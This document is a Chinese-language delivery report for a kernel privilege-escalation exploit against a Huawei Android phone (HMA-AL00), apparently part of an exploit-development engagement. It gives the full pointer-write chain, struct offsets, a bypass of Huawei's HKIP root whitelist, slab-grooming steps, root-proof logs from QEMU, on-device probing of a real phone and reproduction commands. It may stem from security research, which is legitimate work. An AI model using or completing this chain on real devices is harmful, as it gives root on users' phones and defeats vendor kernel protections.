# 交付说明：已交付什么、缺什么、证据在哪

> 状态时间：2026-12-12。源码根 `build/Code_opensource/kernel/`（见 `../README.md` §一）。

---

## 一、已交付：QEMU 上的完整无特权提权（无 `shrink`、无 fake fops、无间接调用）

**证据日志：`work/logs/gl-cred-r35.log`、`gl-cred-r36.log`、`gl-cred-r37.log`
（调整释放顺序后连续三次一次成功）**

```
[leak] S=… slot=… ; tight spray xattr=256
[gl] write1 (read mm->owner) rc=0
[gl] hkip bit:     bits=0xffffff907980c000 pid=207 write@0xffffff907980c014 rc=0
[gl] hkip gid bit: bits=0xffffff907980b000 rc=0
[gl] write2/3 rc=0/0
MARK_UID0 uid=0 euid=0 pid=207
[proof] open /tmp/proof-uid0.txt -> 3 errno=0
[proof] wrote path#0 (uid=0)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
[gl] child status: Uid:	0	0	4294967254	0
```

链条（每一步都只用 `rb_erase` 的指针写）：

| # | 写什么 | 值 | 为什么 |
|---|---|---|---|
| 1 | `&random_table[5].data` | `mm_live + 0x318` | `proc_do_uuid()` 会把该指针处的 16 字节格式化成 `boot_id`，于是读回 `mm->owner`（活子进程的 `task_struct`） |
| 2 | `hkip_uid_root_bits + pid/8 - 5` | 一个内核指针 | 该数组是页对齐 `.bss`；`hkip_get_bit()` 就是 `bits[pos/8]>>(pos%8)`；内核指针第 5 字节恒 `0xff`，所以放在目标位下方 5 字节必然置上本 pid 的位 |
| 3 | `hkip_gid_root_bits + pid/8 - 5` | 同上 | `hkip_check_xid_root()` 先查 UID 再查 GID |
| 4 | `task + 0x8a0`（`real_cred`） | `init_cred` | |
| 5 | `task + 0x8a8`（`cred`） | `init_cred` | |

**为什么需要第 2、3 笔**：`hkip_check_uid_root()` 在 uid 为 0 时
`force_sig(SIGKILL)`（`drivers/hisi/hhee/hkip/critdata.c:57-77`），GID 同理；
而它的第一句 `hkip_get_current_bit(bits, true)` 就是"本任务是否被允许是 root"的
白名单位。实测 `gl-cred-r30`（不置位）与 `gl-cred-r33`（只置 UID 位）都被杀。

**groom（`gl-cred-r*` 全程无 `shrink`）**：目标 slab 由我们自己的对象在
groom CPU 上冻结 → 预填 13 次 push → 1 次 push 触发 `unfreeze_partials()` →
目标页进节点 partial 链 → 收掉 `pre`/`boundary`/`post` 让它变空 →
`discard_slab()` 释放 32 KiB → 用 32700 字节的 xattr（`kmalloc_large` →
`alloc_pages(order=3)`）把它抢回来，内容即假锁/假 waiter。

**要求 (c)**：全链只写数据指针，没有 `file_operations`、没有间接调用，
因此与 `CONFIG_CFI_CLANG` 无关。

---

## 二、偏移来源

| 项 | 值 | 来源 |
|---|---|---|
| `task->real_cred` / `cred` | `0x8a0` / `0x8a8` | `pahole build/kout-arm64/vmlinux`（本机构建，结构布局由头文件与配置决定，与 LTO/CFI 无关） |
| `mm->owner` | `0x318` | 同上 |
| `mm_struct` 步长 / 每 slab 对象 | 896 / 36 | 源码推算 + 真机 `/sys/kernel/slab/mm_struct -> :A-0000896` 印证 |
| `cpu_partial` / `min_partial` | 13 / 5 | `mm/slub.c:3771-3801`、`:3762-3768`、`:3982` |
| 载体深度 | `stack+0x3870`、waiter `stack+0x3bf0` | guest 内实测（`geo3-r1.txt`、`geo4-r1.txt`） |
| 静态符号 | `random_table`、`empty_zero_page`、`init_cred`、`hkip_*_root_bits` | QEMU 的 `/proc/kallsyms` |

---

## 三、真机上已完成的只读实测

| 项 | 结果 |
|---|---|
| 设备 | `192.168.1.4:5555`，`uid=2000(shell)`、`SELinux Enforcing`、`CapEff=0`、`CapBnd=0xc0` |
| 内核 | `4.14.116 #1 SMP PREEMPT Wed Jan 24 2024`，Android clang 9.0.3 (r353983c) |
| `CONFIG_CFI` | 有（`/proc/config.gz`，命中 5 处） |
| 载体 | **`ioctl(/dev/hwlog_exception, 0xad01, 1288B)` 返回 0**（SELinux 按 `ioctlcmd` 逐条放行） |
| `mm_struct` 别名 | `/sys/kernel/slab/mm_struct -> :A-0000896` |
| `/dev/hwlog_exception` | `crw-rw--w- root:log`，shell 在 `log` 组：可写、读路径也允许（`r_all`），但设备空闲时无条目 |

---

## 四、真机上已经打通的部分（2026-12-12）

| 项 | 证据 |
|---|---|
| 固件与设备一致 | 设备 `ro.build.description` = `HMA-AL00-user 104.0.0 HUAWEIHMA-AL00 121-CHN-LGRP1`；`update_full_base.zip` 的 `VERSION.mbn` 同为 104.0.0.121；解出的内核对 `/proc/version` **逐字节相同**（`work/ota/NOTES.md`） |
| 设备内核符号表 | `scripts/kallsyms-extract.py` 从 `Image-hma` 解出 **205184 个符号**（`work/ota/Image-hma.kallsyms`），六个必需符号见 `work/ota/syms-hma.txt` |
| 载体 | `ioctl(/dev/hwlog_exception, 0xad01, 1288B)` 返回 0（SELinux 按 ioctlcmd 放行） |
| KernelSnitch（拿 mm） | 判据改为"相对下降 ≥4 倍"后在真机上多次成功：`mm=0xfffffff02e3b0000`、`0xffffffeff6bede80`、`0xffffffefd8e28380`、`0xffffffeff058e580`（`work/logs/dev-groom-r2..r9.log`） |
| groom 机制 | 冻结、放空、窗口内 spray 的代码路径在真机上全部执行到（`dev-groom-r9`） |

## 五、未交付：真机剩余两个硬点

1. **order-3 spray 在真机不可用**。`mount(tmpfs)` 被拒（errno=13），退回
   `/data/local/tmp/glx` 后 `setxattr` 仍全失败（`tight spray: xattr=0`，SELinux
   禁止 shell 域写 xattr）。要拿到 32 KiB 的 order-3 分配只剩 AF_UNIX 大报文：
   `SPRAY_BYTES` 需从 3776（+320 = 4096，order-0）提到 ~32448，并解决 socket
   缓冲容量与页内 headroom 偏移。
2. **slide 未知**。设备 `CONFIG_RANDOMIZE_BASE=y`，`/proc/cmdline`、`/dev/device-tree`、
   pstore、buddyinfo 全部被拒，无法确认是否 `nokaslr`。若随机化生效，需要移植
   HLK 的"捕获真实 task 指针 + 优先级 oracle"（`refs/ghostlock-hlk-al00/exploit/ghost1.c`）。

这两件都是"移植 + 调参 + 多轮真机验证"的量级，在本目标窗口内未收敛。

## 六、复现

```bash
bash scripts/check-docs.sh

# QEMU 全链（约 20~25 分钟；spray 命中率约 2/3，连续三次成功记录见 work/logs/gl-cred-r3[567].log）
TIMEOUT=1200 bash scripts/run-exploit.sh exploit/build/ghostlock-cred gl-cred-rN 1200 \
     0xffffffc000000000,0xffffffc080000000
grep -a "PROOF:" work/logs/gl-cred-rN.log

# 设备：只做 groom、不做指针写
adb push exploit/build/ghostlock-groomonly /data/local/tmp/gl-groomonly
adb push work/ota/syms-hma.txt /data/local/tmp/syms.txt
adb shell 'cd /data/local/tmp && ./gl-groomonly 0xffffffc000000000 0xffffffc080000000'
```
